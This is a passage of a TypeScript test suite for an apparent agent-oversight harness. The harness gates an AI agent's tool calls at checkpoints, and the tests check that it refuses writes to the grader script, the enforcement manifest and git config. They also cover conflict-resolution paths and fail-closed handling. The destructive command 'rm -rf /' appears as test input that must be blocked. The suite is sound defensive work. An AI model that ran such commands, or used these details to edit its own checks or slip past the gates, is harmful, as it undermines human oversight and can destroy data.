    g("config", "user.email", "t@example.com");
    g("config", "user.name", "t");
    mkdirSync(join(repo, "scripts"), { recursive: true });
    writeFileSync(join(repo, "scripts", "parallel_work_check.py"), "x\n");
    writeFileSync(join(repo, "x.ts"), "base\n");
    g("add", ".");
    g("commit", "-qm", "c1");
    g("checkout", "-qb", "other");
    writeFileSync(join(repo, "x.ts"), "other\n");
    g("commit", "-qam", "c2");
    g("checkout", "-q", "main");
    writeFileSync(join(repo, "x.ts"), "main\n");
    g("commit", "-qam", "c3");
    try { g("merge", "other"); } catch { /* the conflict is the fixture */ }
    const grader = join(repo, "scripts", "parallel_work_check.py");
    _setTokenFileForTest(null);
    _setRebaseProbeForTest(() => true);
    // seed the grader INTO the unmerged set so only the IDENTITY bound can refuse it
    _setConflictedProbeForTest(() => ["scripts/parallel_work_check.py"]);
    ok(!checkpointWriteTargetAllowed(grader, repo), "CONTROL (repo root): the grader is refused by identity");
    ok(!checkpointWriteTargetAllowed(grader, sub), "SUBDIR cwd: the grader is STILL refused (round 6, F3)");
    ok(!checkpointWriteTargetAllowed("enforcement/dangerous-ops.txt", sub), "SUBDIR cwd: the manifest is refused too");
    ok(validateToolCall("write", "", checkpointStep(), "gate", grader).block, "validateToolCall agrees at the root");
    // the git dir is resolved from the top level as well (a subdir has no .git)
    _setConflictedProbeForTest(() => [".git/config"]);
    ok(!checkpointWriteTargetAllowed(join(repo, ".git", "config"), sub), "the git dir is refused from a subdir cwd");
    // ⛔ THE ROW THAT ACTUALLY DISCRIMINATES THE IDENTITY BOUND (round 6, F3): with
    // the old `cwd`-relative base, `resolve(top, "scripts/...")` became
    // `scripts/scripts/...`, so the grader was not recognised — and CONTAINMENT did
    // not save it either, because with that bug the containment root was the subdir
    // and `scripts/` is INSIDE it. A cwd that CONTAINS the artefact is the only
    // placement where the two bounds do not mask each other, and the artefact must
    // be in the unmerged set or the unmerged bound refuses it for the wrong reason.
    const scripts = join(repo, "scripts");
    _setConflictedProbeForTest(() => ["scripts/parallel_work_check.py"]);
    ok(!checkpointWriteTargetAllowed(grader, repo), "CONTROL (root): refused with the grader unmerged");
    ok(!checkpointWriteTargetAllowed(grader, scripts), "cwd INSIDE scripts/: the grader is refused by IDENTITY (not by containment)");
    // and a genuine conflict is still resolvable (the bound did not close the window)
    _setConflictedProbeForTest(() => ["x.ts"]);
    ok(checkpointWriteTargetAllowed(join(repo, "x.ts"), sub), "an ordinary conflict is writable from a subdir cwd");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); rmSync(base, { recursive: true, force: true }); }
});

await test("#1418 F2 (round 4): conflictedPaths resolves git's --full-name output against the TOP LEVEL, not cwd", () => {
  const base = mkdtempSync(join(tmpdir(), "ckpt-sub-"));
  try {
    const repo = join(base, "repo");
    mkdirSync(repo, { recursive: true });
    const g = (...a: string[]) => execFileSync("git", a, { cwd: repo, encoding: "utf-8", stdio: ["ignore", "pipe", "ignore"] });
    g("init", "-q", "-b", "main");
    g("config", "user.email", "t@example.com");
    g("config", "user.name", "t");
    writeFileSync(join(repo, "x.ts"), "base\n");
    g("add", ".");
    g("commit", "-qm", "c1");
    g("checkout", "-qb", "other");
    writeFileSync(join(repo, "x.ts"), "other\n");
    g("commit", "-qam", "c2");
    g("checkout", "-q", "main");
    writeFileSync(join(repo, "x.ts"), "main\n");
    g("commit", "-qam", "c3");
    try { g("merge", "other"); } catch { /* the conflict is the fixture */ }
    const sub = join(repo, "sub");
    mkdirSync(sub, { recursive: true });
    const paths = conflictedPaths(sub); // cwd BELOW the repo root
    equal(paths.length, 1, "one unmerged path");
    equal(realpathSync(paths[0]!), realpathSync(join(repo, "x.ts")), "resolved against the TOP LEVEL, so a subdir cwd is not a different path");
    // ⛔ THE COMPOSITE, NOT THE LEAF (review round 5, F2 — measured). The leaf
    // above was already correct while `checkpointWriteTargetAllowed` bound
    // CONTAINMENT by `cwd`: a subdir session got the conflict LISTED and then
    // DENIED as outside the checkout, so the remedy was still refused (the same
    // class as the bug this PR exists to fix, with the doc claiming otherwise).
    ok(
      checkpointWriteTargetAllowed(paths[0]!, sub),
      "the composite allowance agrees with the set it just reported — a subdir cwd is not a refusal",
    );
  } finally { rmSync(base, { recursive: true, force: true }); }
});

// #1418 review round 9, F1 — GIT'S OUTPUT IS SEMANTIC, SO THE PARSE MAY NOT BE
// LEXICAL. `git ls-files -u` C-QUOTES a non-ASCII path by default
// (`core.quotepath`), so the set held `"men\303\272 caf\303\251.txt"` — a spelling
// that does not exist on disk. Consequence, measured: the REAL conflicted file was
// refused as "not unmerged" (edit/write blocked — the exact stranding #1418
// removes) while the quoted junk path was ADMITTED. `-z` never quotes.
await test("#1418 F1 (round 9): a C-QUOTED non-ASCII conflict resolves to the REAL file, never to git's escape", () => {
  const base = mkdtempSync(join(tmpdir(), "ckpt-quote-"));
  try {
    const repo = join(base, "repo");
    mkdirSync(repo, { recursive: true });
    const g = (...a: string[]) => execFileSync("git", a, { cwd: repo, encoding: "utf-8", stdio: ["ignore", "pipe", "ignore"] });
    g("init", "-q", "-b", "main");
    g("config", "user.email", "t@example.com");
    g("config", "user.name", "t");
    const name = "men\u00fa caf\u00e9.txt"; // the non-ASCII name IS the fixture
    writeFileSync(join(repo, name), "base\n");
    g("add", ".");
    g("commit", "-qm", "c1");
    g("checkout", "-qb", "other");
    writeFileSync(join(repo, name), "other\n");
    g("commit", "-qam", "c2");
    g("checkout", "-q", "main");
    writeFileSync(join(repo, name), "main\n");
    g("commit", "-qam", "c3");
    try { g("merge", "other"); } catch { /* the conflict is the fixture */ }
    // NON-VACUITY: the fixture really is quoted without `-z`. If git ever stops
    // quoting by default this row would go inert, and an inert row reads as green.
    ok(g("ls-files", "-u", "--full-name").includes('"'), "the fixture is C-quoted by git without -z (so -z is what the row measures)");
    const paths = conflictedPaths(repo);
    equal(paths.length, 1, "one unmerged path");
    equal(realpathSync(paths[0]!), realpathSync(join(repo, name)), "the set holds the REAL path, not the quoted spelling");
    ok(!paths.some((x) => x.includes("\\303")), "no C-quote escape leaks into the set");
    // the composite: the file the lane must repair is writable, and the quoted
    // junk spelling — which is NOT the conflict — is refused.
    ok(checkpointWriteTargetAllowed(join(repo, name), repo), "the REAL conflicted file is writable (this was the blocked half)");
    ok(!checkpointWriteTargetAllowed(join(repo, '"men\\303\\272 caf\\303\\251.txt"'), repo), "git's QUOTED spelling is not an unmerged path");
  } finally { rmSync(base, { recursive: true, force: true }); }
});

await test("#1418 F2 (round 3): with NO conflicted set (real git) every write is denied — fail-closed", () => {
  _setTokenFileForTest(null);
  _setRebaseProbeForTest(() => true);
  _setConflictedProbeForTest(null); // real `git ls-files -u` in this checkout
  try {
    ok(Array.isArray(conflictedPaths()) && conflictedPaths().length === 0, "this checkout has no unmerged paths");
    ok(!checkpointWriteTargetAllowed("src/a.ts"), "no unmerged path ⇒ no write target is allowed");
    ok(validateToolCall("write", "", checkpointStep(), "gate", "src/a.ts").block, "and the call blocks");
  } finally { _setRebaseProbeForTest(null); }
});

await test("#1418 F1: the full CONFLICT loop is reachable at one pending checkpoint (rebase stops → edit → add → continue)", () => {
  _setTokenFileForTest(null);
  _setRebaseProbeForTest(() => true);
  _setConflictedProbeForTest(() => ["src/conflicted.ts"]);
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    ok(!validateToolCall("bash", "git rebase origin/main", step, "gate").block, "rebase reachable");
    ok(!validateToolCall("edit", "", step, "gate", "src/conflicted.ts").block, "conflict resolution reachable");
    ok(!validateToolCall("bash", "git add src/conflicted.ts", step, "gate").block, "staging reachable");
    ok(!validateToolCall("bash", "git rebase --continue", step, "gate").block, "continuation reachable");
    ok(!validateToolCall("bash", "parallel_work_check.sh implement", step, "gate").block, "checker re-run reachable");
    // …and the allowance dies once NEITHER arm holds. It does NOT die with the
    // rebase alone (review round 9, F2): an autostash reapply conflict leaves
    // `UU` paths with no `rebase-merge/` marker, and the content fix must stay
    // reachable there. Nothing can LAND what is written in that state either —
    // `git rebase --continue` has no rebase to continue and `git commit` is
    // blocked — so the step still cannot advance without a fresh CLEAR token.
    _setRebaseProbeForTest(() => false);
    ok(!validateToolCall("edit", "", step, "gate", "src/conflicted.ts").block, "the UNMERGED arm alone keeps the conflict writable (round 9, F2)");
    _setConflictedProbeForTest(() => []);
    ok(validateToolCall("edit", "", step, "gate", "src/conflicted.ts").block, "edit re-blocked once no rebase and no unmerged path remain");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); }
});

await test("#1418 F1: rebaseInProgress() follows the linked-worktree `.git` FILE indirection and fails closed", () => {
  const base = mkdtempSync(join(tmpdir(), "ckpt-rebase-"));
  try {
    const plain = join(base, "plain");
    mkdirSync(join(plain, ".git", "rebase-merge"), { recursive: true });
    ok(rebaseInProgress(plain), "a normal checkout with .git/rebase-merge → in progress");

    const wtee = join(base, "wt");
    const realGit = join(base, "main-git", "worktrees", "w1");
    mkdirSync(join(realGit, "rebase-apply"), { recursive: true });
    mkdirSync(wtee, { recursive: true });
    writeFileSync(join(wtee, ".git"), `gitdir: ${realGit}\n`);
    ok(rebaseInProgress(wtee), "a LINKED WORKTREE (.git is a file) resolves its gitdir → in progress");

    const idle = join(base, "idle");
    mkdirSync(join(idle, ".git"), { recursive: true });
    ok(!rebaseInProgress(idle), "no rebase markers → false");
    ok(!rebaseInProgress(join(base, "does-not-exist")), "no checkout at all → false (fail-closed, never throws)");
  } finally { rmSync(base, { recursive: true, force: true }); }
});

await test("#1418 the audit's allowed list names bash (the contract says bash IS usable at the gate)", () => {
  const allow = getExpectedToolsForStep(checkpointStep()).allow;
  ok(allow.includes("read") && allow.includes("loop_enforcer"), "escape tools present");
  ok(allow.includes("bash"), "bash present — a stranded lane reading the audit must see the checker reachable");
});

await test("#1418 guidance names the STALE remedy concretely (no placeholder, escape-conformant)", () => {
  _setTokenFileForTest(null);
  const g = gateGuidance(checkpointStep(), "gate");
  ok(g.includes("STALE"), "names the STALE verdict");
  ok(g.includes("git fetch") && g.includes("git rebase --autostash origin/main"), "names fetch + the DIRTY-TREE rebase form concretely");
  for (const cmd of ["git fetch", "git rebase origin/main", "git rebase --autostash origin/main"]) {
    ok(isCheckpointEscape("bash", cmd), `${cmd} named in guidance passes the escape check`);
  }
  ok(!g.includes("$"), "no $VAR — the escape regex rejects $");
  ok(!g.includes("<") && !g.includes(">"), "no placeholder brackets — < > fail the escape");
  // #1418 (review round 9, F3): `git rebase --continue` runs git's COMMIT step,
  // which may open an editor — no TTY means it fails ("Terminal is dumb, but
  // EDITOR unset") or hangs in one, so the documented sequence would stop one
  // command short of the remedy on exactly the conflict path it exists for. The
  // escape must NOT be widened to supply it (an env prefix is the
  // `git -c core.pager=…` vector this PR closes), so the hint states the
  // PRECONDITION and names the honest exit.
  ok(g.includes("GIT_EDITOR=true"), "the hint names the no-op editor the environment must supply");
  ok(/editor/i.test(g) && /no TTY/i.test(g), "…and says WHY (a commit step that wants an editor, no TTY)");
  ok(/end your turn and report/i.test(g), "…and names the honest exit when the environment cannot supply one");
  ok(!/^GIT_EDITOR=true git/im.test(g), "it does NOT prescribe an env PREFIX on the command (sole-command only)");
});

// #1418 review round 9, F2 — THE STATE THE PR'S OWN NEWLY-ADMITTED FLAG CREATES.
// `git rebase --autostash` finishes its replay and THEN the stash reapply conflicts
// (measured on git 2.43.0: rc=0, "Applying autostash resulted in conflicts", NO
// `rebase-merge/` marker, index `UU`). Gating the content fix on
// `rebaseInProgress()` alone refused the WRITE while admitting the blanket
// `git add` that stages the conflict MARKERS — exactly inverted, and the checker
// has no conflict-marker check. The window is now "rebasing OR unmerged".
await test("#1418 F2 (round 9): an autostash-reapply conflict has UNMERGED paths but NO rebase — the content fix must still be admitted", () => {
  _setTokenFileForTest(null);
  _setRebaseProbeForTest(() => false);            // measured: no rebase-merge/ dir
  _setConflictedProbeForTest(() => ["s.txt"]);    // measured: index UU
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    ok(!validateToolCall("edit", "", step, "gate", "s.txt").block, "edit admitted on the unmerged path with no rebase in progress");
    ok(!validateToolCall("write", "", step, "gate", "s.txt").block, "write admitted too");
    ok(!validateToolCall("bash", "git add s.txt", step, "gate").block, "staging still admitted (it was ALREADY admitted — that is the inversion)");
    // the WIDENING IS NOT AN OPENING: a non-conflicted path is still refused in
    // exactly this state, and nothing can COMMIT what is written (no rebase to
    // continue; `git commit` is blocked), so the step cannot advance.
    ok(validateToolCall("edit", "", step, "gate", "src/impl.ts").block, "a NON-conflicted path is still refused");
    ok(validateToolCall("bash", "git commit -m x", step, "gate").block, "`git commit` stays blocked");
    _setConflictedProbeForTest(() => []);
    ok(validateToolCall("edit", "", step, "gate", "s.txt").block, "with neither arm holding, the write is blocked again (fail-closed)");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); }
});

await test("malformed bash events → fail-closed BLOCK, no throw (input:{} / undefined / 42 / null)", () => {
  const step = checkpointStep();
  // handler converts nullish → "" before validateToolCall (?? ""); 42 passes
  // through as a non-string and hits the type-guard.
  const rNull = validateToolCall("bash", null as any, step, "gate");
  ok(rNull.block, "null blocked (type-guard, fail-closed)");
  const r42 = validateToolCall("bash", 42 as any, step, "gate");
  ok(r42.block, "numeric command blocked (type-guard)");
  ok((r42.reason || "").includes("malformed"), "malformed reason present for 42");
  const rUndef = validateToolCall("bash", undefined as any, step, "gate");
  ok(rUndef.block, "undefined blocked (type-guard, fail-closed)");
  const rEmpty = validateToolCall("bash", "", step, "gate");
  ok(rEmpty.block, "empty string blocked (no escape match)");
  ok(!(rEmpty.reason || "").includes("malformed"), "empty string → token reason (not malformed)");
});

await test("malformed bash EVENTS through the real handler → blocked, no exception escapes", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/check/SKILL.md", [checkpointStep()], 0);
        const res1 = await handlers.tool_call!({ toolName: "bash", input: {} });
        ok(res1 && res1.block, "input:{} blocked");
        const res2 = await handlers.tool_call!({ toolName: "bash", input: { command: undefined } });
        ok(res2 && res2.block, "command:undefined blocked");
        const res3 = await handlers.tool_call!({ toolName: "bash", input: { command: 42 } });
        ok(res3 && res3.block, "command:42 blocked");
        const res4 = await handlers.tool_call!({ toolName: "bash", input: { command: null } });
        ok(res4 && res4.block, "command:null blocked");
        const blocked = auditEntries.filter((x) => x.event === "blocked");
        ok(blocked.length >= 4, "all four malformed calls audited (no exception escaped)");
      },
    );
  } finally { auditRelease(); }
});

await test("escape at an ok-checkpoint → BLOCKED by the checkpoint_token_fresh execution guard", () => {
  try {
    _setRepoForTest(TEST_REPO); // #383 gate-mode binding: the fresh token must bind to TEST_REPO
    writeToken(new Date().toISOString(), { phase: "plan" });
    const r = validateToolCall("bash", "parallel_work_check.sh plan", checkpointStep(), "gate");
    ok(r.block, "checker re-run blocked at ok-checkpoint");
    ok((r.reason || "").includes("do NOT re-run"), "token_fresh guidance present");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("read/loop_enforcer still allowed at an ok-checkpoint", () => {
  try {
    _setRepoForTest(TEST_REPO); // #383 gate-mode binding: the fresh token must bind to TEST_REPO
    writeToken(new Date().toISOString(), { phase: "plan" });
    ok(!validateToolCall("read", "", checkpointStep(), "gate").block);
    ok(!validateToolCall("loop_enforcer", "", checkpointStep(), "gate").block);
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("non-checker tool at a fresh-ok checkpoint → allowed (friction fix: the step already advanced; the next step validates)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined }, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      writeToken(new Date().toISOString(), { phase: "plan" });
      const res = await handlers.tool_call!({ toolName: "write", toolCallId: "w1", input: { path: "x", content: "y" } });
      ok(!res || !res.block, "write allowed at fresh-ok checkpoint (blocked-call rule already advanced)");
      equal(_stackForTest()[0]!.stepIndex, 1, "advance happened");
      ok(!auditEntries.some((x) => x.event === "blocked"), "no spurious blocked audit in the success path");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("#1418 (round 5, F4): a REMEDY bash at a fresh-ok checkpoint is not blocked (the row the PR body claimed and did not have)", async () => {
  // The PR body listed "the ok-checkpoint non-block case" as a new pin; the only
  // ok-checkpoint rows were pre-existing and exercised `write`, not a remedy
  // `bash`. Without this row, the ok-checkpoint guard could start refusing the
  // stale-branch remedy and nothing would red — the remedy is only ever useful
  // when the step is fresh-ok or pending, so both halves need a pin.
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined }, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setRepoForTest(TEST_REPO);
      writeToken(new Date().toISOString(), { phase: "plan" });
      _setRemotesProbeForTest(() => REMOTES);
      try {
        const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "rm-ok", input: { command: "git fetch" } });
        ok(!res || !res.block, "the stale-branch remedy still runs at a fresh-ok checkpoint");
        const reb = await handlers.tool_call!({ toolName: "bash", toolCallId: "rm-ok2", input: { command: "git rebase origin/main" } });
        ok(!reb || !reb.block, "…and so does the rebase step");
      } finally { _setRemotesProbeForTest(null); }
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("handler: checker re-run at a fresh-ok checkpoint → audit event checkpoint_token_fresh (the documented 4-event set)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined }, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      writeToken(new Date().toISOString(), { phase: "plan" });
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "tf1", input: { command: "parallel_work_check.sh plan" } });
      ok(res && res.block, "checker re-run blocked at fresh-ok checkpoint");
      equal(_stackForTest()[0]!.stepIndex, 1, "advance still happened (blocked-call rule)");
      const fresh = auditEntries.filter((x) => x.event === "checkpoint_token_fresh");
      equal(fresh.length, 1, "distinct checkpoint_token_fresh event emitted");
      ok(!auditEntries.some((x) => x.event === "blocked" && x.tool === "bash"), "not logged as generic blocked");
      ok((fresh[0]!.reason as string).includes("do NOT re-run"), "reason carries the token_fresh guidance");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("escape works under strict mode too", () => {
  ok(!validateToolCall("bash", "parallel_work_check.sh plan", checkpointStep(), "strict").block);
  ok(validateToolCall("bash", "rm -rf /", checkpointStep(), "strict").block);
});

await test("wrong-phase checker at a pending checkpoint → BLOCKED (would write a never-satisfying token)", () => {
  const r = validateToolCall("bash", "parallel_work_check.sh implement", checkpointStep(), "gate");
  ok(r.block, "wrong-phase escape blocked");
  ok((r.reason || "").includes("requires phase \"plan\""), "guidance names the correct phase");
});

// ── #357 Task 7: mode-independent advancement + marker contract ──
section("checkpoint advancement (c) — marker contract");

function checkpointSkillSteps(): Step[] {
  return [
    makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" }),
    makeStep({ name: "implement", gate: "auto" }),
  ];
}

const GATE_ENV = { PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined };

await test("valid-token-advance: tool_call at an ok-checkpoint advances (blocked-call rule), tool_result does NOT re-advance", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      writeToken(new Date().toISOString(), { phase: "plan" });
      const res = await handlers.tool_call!({ toolName: "read", toolCallId: "c1", input: { path: "x" } });
      ok(!res || !res.block, "read allowed at ok-checkpoint");
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced to implement step");
      await handlers.tool_result!({ toolName: "read", toolCallId: "c1" });
      equal(_stackForTest()[0]!.stepIndex, 1, "no double-advance via tool_result (ok marker suppression)");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("producer-timing: escape tool_call allowed (no advance); token written; tool_result advances on ok-now", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "e1", input: { command: "parallel_work_check.sh plan" } });
      ok(!res || !res.block, "escape allowed");
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance at tool_call (token not ok yet)");
      writeToken(new Date().toISOString(), { phase: "plan" }); // checker completes, writes token
      await handlers.tool_result!({ toolName: "bash", toolCallId: "e1" });
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced on !ok@call → ok@result transition");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("fail-open guard: failing checker run leaves token non-ok → NO advance", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      await handlers.tool_call!({ toolName: "bash", toolCallId: "e2", input: { command: "parallel_work_check.sh plan" } });
      // checker FAILED (e.g. UNKNOWN) — token absent: tool_result must NOT advance
      await handlers.tool_result!({ toolName: "bash", toolCallId: "e2" });
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance — token still non-ok (fail-open guard)");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("back-to-back checkpoint pair: exactly ONE advance per call (same-call suppression)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      const pair = [
        makeStep({ name: "check1", gate: "checkpoint", token_phase: "plan" }),
        makeStep({ name: "check2", gate: "checkpoint", token_phase: "plan" }),
        makeStep({ name: "impl", gate: "auto" }),
      ];
      _pushSkillForTest("/repo/skills/pair/SKILL.md", pair, 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      writeToken(new Date().toISOString(), { phase: "plan" });
      await handlers.tool_call!({ toolName: "read", toolCallId: "a", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "call A advanced check1 → check2");
      await handlers.tool_result!({ toolName: "read", toolCallId: "a" });
      equal(_stackForTest()[0]!.stepIndex, 1, "call A's tool_result did NOT advance check2");
      await handlers.tool_call!({ toolName: "read", toolCallId: "b", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 2, "call B advanced check2 → impl");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("completion-order reversal: two sibling escape calls, token written → exactly ONE advance", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      await handlers.tool_call!({ toolName: "bash", toolCallId: "e1", input: { command: "parallel_work_check.sh plan" } });
      await handlers.tool_call!({ toolName: "bash", toolCallId: "e2", input: { command: "parallel_work_check.sh plan" } });
      equal(_stackForTest()[0]!.stepIndex, 0, "both allowed, no advance yet");
      writeToken(new Date().toISOString(), { phase: "plan" });
      await handlers.tool_result!({ toolName: "bash", toolCallId: "e2" }); // e2 completes FIRST
      equal(_stackForTest()[0]!.stepIndex, 1, "e2 advanced (marker current)");
      await handlers.tool_result!({ toolName: "bash", toolCallId: "e1" }); // e1 late
      equal(_stackForTest()[0]!.stepIndex, 1, "e1 stale marker rejected — no second advance");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("distinct-sibling-after-advance (1C): sibling B validated against the NEXT step after A advanced", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      const steps = [
        makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" }),
        makeStep({ name: "review", gate: "verifier" }),
      ];
      _pushSkillForTest("/repo/skills/sib/SKILL.md", steps, 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      writeToken(new Date().toISOString(), { phase: "plan" });
      const a = await handlers.tool_call!({ toolName: "read", toolCallId: "a", input: { path: "x" } });
      ok(!a || !a.block, "A allowed at ok-checkpoint");
      equal(_stackForTest()[0]!.stepIndex, 1, "A advanced to the verifier step");
      const b = await handlers.tool_call!({ toolName: "bash", toolCallId: "b", input: { command: "rm -rf /" } });
      ok(b && b.block, "B blocked by the NEXT (verifier) step — not re-validated against the checkpoint");
      ok((b.reason as string).includes("verifier"), "B's reason is the verifier gate");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("concurrent cross-phase escape race: wrong-phase sibling blocked, exactly one advance, no strand", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      const right = await handlers.tool_call!({ toolName: "bash", toolCallId: "r", input: { command: "parallel_work_check.sh plan" } });
      ok(!right || !right.block, "right-phase escape allowed");
      const wrong = await handlers.tool_call!({ toolName: "bash", toolCallId: "w", input: { command: "parallel_work_check.sh implement" } });
      ok(wrong && wrong.block, "wrong-phase sibling blocked (never writes a never-satisfying token)");
      writeToken(new Date().toISOString(), { phase: "plan" });
      await handlers.tool_result!({ toolName: "bash", toolCallId: "r" });
      equal(_stackForTest()[0]!.stepIndex, 1, "right-phase advance — no strand");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("marker cap/evict: sustained allowed calls with no tool_result → map bounded, evicted marker's late result does NOT advance", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      for (let i = 0; i < 60; i++) {
        await handlers.tool_call!({ toolName: "bash", toolCallId: `evict-${i}`, input: { command: "parallel_work_check.sh plan" } });
      }
      ok(_markerCountForTest() <= 50, `marker map bounded (got ${_markerCountForTest()})`);
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance — no token yet");
      // a late tool_result for an EVICTED (oldest) marker must not advance
      await handlers.tool_result!({ toolName: "bash", toolCallId: "evict-0" });
      equal(_stackForTest()[0]!.stepIndex, 0, "evicted marker's tool_result does not advance");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("sub-skill-read ordering: checkpoint-owner via stack-walk — sub-skill above does NOT hijack the owner's advance", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/parent/SKILL.md", checkpointSkillSteps(), 0); // parent at checkpoint
      _pushSkillForTest("/repo/skills/sub/SKILL.md", [makeStep({ name: "auto1" })], 0); // sub-skill above
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "s1", input: { command: "parallel_work_check.sh plan" } });
      ok(!res || !res.block, "escape allowed (owner found via stack-walk)");
      writeToken(new Date().toISOString(), { phase: "plan" });
      await handlers.tool_result!({ toolName: "bash", toolCallId: "s1" });
      const stack = _stackForTest();
      equal(stack[0]!.stepIndex, 1, "PARENT (owner) advanced");
      equal(stack[1]!.stepIndex, 0, "sub-skill untouched");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("warn first-call advance: checkpoint_skipped_warn is the ONLY audit, no warn_blocked / allowed double-entry", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
